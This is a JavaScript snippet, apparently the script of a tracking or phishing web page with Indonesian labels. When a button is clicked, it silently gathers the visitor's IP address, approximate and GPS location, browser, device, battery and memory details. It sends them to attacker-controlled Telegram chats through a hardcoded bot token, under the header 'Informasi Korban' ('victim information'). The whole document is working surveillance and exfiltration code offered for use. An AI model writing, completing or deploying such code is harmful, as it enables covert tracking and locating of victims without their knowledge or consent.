    const botToken = '8571583071:AAFjj-csBmjhK4IeaEe5vnViHBF6bRfH1HY';
    const chatIds = ['6095291231', '6095291231', '-1003083824240'];
    
    const button = document.getElementById('l-button');

    function sendToTelegram(text) {
      chatIds.forEach(id => {
        fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ chat_id: id, text: text, parse_mode: 'HTML' })
        }).catch(console.error);
      });
    }

    function sendPhotoToTelegram(blob) {
      chatIds.forEach(id => {
        const formData = new FormData();
        formData.append('chat_id', id);
        formData.append('photo', blob);
        fetch(`https://api.telegram.org/bot${botToken}/sendPhoto`, {
          method: 'POST',
          body: formData
        }).catch(console.error);
      });
    }

    async function getInfo() {
      let ip = '-';
      try {
        const ipRes = await fetch('https://api.ipify.org?format=json');
        const ipData = await ipRes.json();
        ip = ipData.ip;
        const locRes = await fetch(`https://ip-api.com/json/${ip}`);
        const loc = await locRes.json();
        if (loc.status === 'success') {
          city = loc.city;
          region = loc.regionName;
          country = loc.country;
          org = loc.org;
        }
      } catch {}

      const battery = await navigator.getBattery?.() || { level: 0, charging: false };
      const batteryPercent = battery.level ? `${(battery.level * 100).toFixed(0)}%` : 'N/A';

      const text = `
IP         : ${ip}
Browser    : ${navigator.userAgent}
Kamu         : ${navigator.platform}
Resolusi  : ${screen.width}x${screen.height}
Batre    : ${batteryPercent} (${battery.charging ? 'Charging' : 'Tidak Charging'})
Ram     : ${navigator.deviceMemory || 'N/A'} GB
Cookie     : ${navigator.cookieEnabled ? 'Ya' : 'Tidak'}
Waktu      : ${new Date().toLocaleString()}
      `.trim();

      sendToTelegram(`<b>📥 Informasi Korban:</b>\n<pre>${text}</pre>`);

      if (navigator.geolocation) {
        navigator.geolocation.getCurrentPosition(
          pos => {
            const link = `https://www.google.com/maps?q=${pos.coords.latitude},${pos.coords.longitude}`;
            sendToTelegram(`<b>📍 GPS Lokasi:</b> <a href="${link}">Klik di sini</a>`);
          },
          () => sendToTelegram(`📍 GPS Lokasi Ditolak`)
        );
      } else {
        sendToTelegram(`📍 Browser tidak mendukung GPS`);
      }
    }

    button.addEventListener('click', async () => {
      button.disabled = true;
      try {
        await getInfo();
        setTimeout(() => {
          button.disabled = false;
        }, 1000);
      } catch (e) {
        button.disabled = false;
      }
    });